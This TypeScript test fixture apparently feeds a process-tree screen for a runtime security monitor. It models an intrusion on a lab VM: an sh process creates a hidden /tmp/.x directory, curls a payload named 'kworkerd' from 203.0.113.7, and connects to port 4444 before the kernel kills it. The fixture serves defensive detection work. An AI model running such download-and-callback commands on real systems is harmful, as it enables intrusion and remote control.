import type { components } from '../api/generated/schema'
import { execId, LEDGER_EVENTS } from './ledger-events'

type S = components['schemas']
type Node = S['TreeNode']

const at = (time: string): string => `2026-11-25T${time}Z`

/** The process of the checkout container that an entry of the Events fixtures names, by PID. */
function known(pid: number): S['Process'] {
  const found = LEDGER_EVENTS.find((e) => e.process.pid === pid)
  if (found === undefined) throw new Error(`no fixture process ${String(pid)}`)
  return found.process
}

/** A process the Events fixtures do not list: the same shape, from the mockup's row (ProcessTree:112-113). */
function extra(pid: number, ktime: string, command: string, started: string): S['Process'] {
  const space = command.indexOf(' ')
  return {
    ...known(52714),
    exec_id: execId(ktime, pid),
    pid,
    binary: command.slice(0, space),
    args: command.slice(space + 1),
    started: at(started),
  }
}

const node = (process: S['Process'], children: Node[] = []): Node => ({ process, children })

const SERVER = { ...known(1), started: at('13:12:05.000') }
const SHELL = known(52699)
const CURL = known(52706)
const SH = { ...known(52707), parent_exec_id: SHELL.exec_id }
const MKDIR = { ...extra(52709, '9718149000000', '/bin/mkdir -p /tmp/.x', '14:02:11.004'), parent_exec_id: SH.exec_id }
const FETCH = {
  ...extra(52710, '9718155000000', '/usr/bin/curl -fsSL -o /tmp/.x/kworkerd http://203.0.113.7/k', '14:02:11.010'),
  parent_exec_id: SH.exec_id,
}
const CHMOD = known(52712)
// Process 52714 ran for two milliseconds and was killed by the kernel (ProcessTree:68).
// Tetragon leaves out the status of a process a signal ended, which reads as 0.
export const KILLED: S['Process'] = { ...known(52714), exited: at('14:02:11.482'), exit_signal: 'SIGKILL', exit_status: 0 }

/** The exec ID of the process the mockup selects. */
export const KILLED_EXEC_ID = KILLED.exec_id

/** 31 runs of the health check, one every 30 seconds from 13:47:00Z (ProcessTree:108). */
const RUNS: Node[] = Array.from({ length: 31 }, (_, i) => {
  const start = Date.parse(at('13:47:00.000')) + i * 30_000
  return node({
    ...known(52651),
    exec_id: execId(String(9_000_000_000_000 + i * 30_000_000_000), 50_000 + i),
    parent_exec_id: SERVER.exec_id,
    pid: 50_000 + i,
    started: new Date(start).toISOString(),
    exited: new Date(start + 110).toISOString(),
    exit_status: 0,
  })
})

/** The forest of the Process tree mockup (ProcessTree:107-115), children in the mockup's order. */
export const TREE: S['ProcessTree'] = {
  roots: [
    node(SERVER, [
      ...RUNS,
      node(SHELL, [node(CURL), node(SH, [node(MKDIR), node(FETCH), node(CHMOD), node(KILLED)])]),
    ]),
  ],
  truncated: false,
}

/** An entry of the tree's own two extra processes. */
function entryOf(id: string, process: S['Process'], severity: S['Severity'], time: string): S['Entry'] {
  return {
    id,
    at: at(time),
    node: 'lab-vm-01',
    kind: 'exec',
    severity,
    process: { ...process, exited: null, exit_signal: '', exit_status: null, replaced_by: null },
    hook: '',
    args: [],
    policy: '',
    tags: [],
    action: '',
    gaps: [],
    exit_signal: '',
    exit_status: null,
  }
}

/**
 * What a read of the checkout container at the API's largest page (the tree's) answers, newest
 * first: the 16 entries of the Events fixtures, with the kill's connection as the mockup words it
 * (ProcessTree:76), and one exec each for the two processes the Events fixtures lack. The marks
 * of the tree are made of these; a smaller page (the Events screen's) holds the 16 alone.
 */
export const TREE_ENTRIES: S['Entry'][] = [
  ...LEDGER_EVENTS.map((e) => (e.hook === 'tcp_connect' && e.process.pid === 52714 ? { ...e, args: ['203.0.113.7:4444'] } : e)),
  entryOf('tree-52709', MKDIR, 'low', '14:02:11.004'),
  entryOf('tree-52710', FETCH, 'high', '14:02:11.010'),
].sort((a, b) => b.at.localeCompare(a.at))
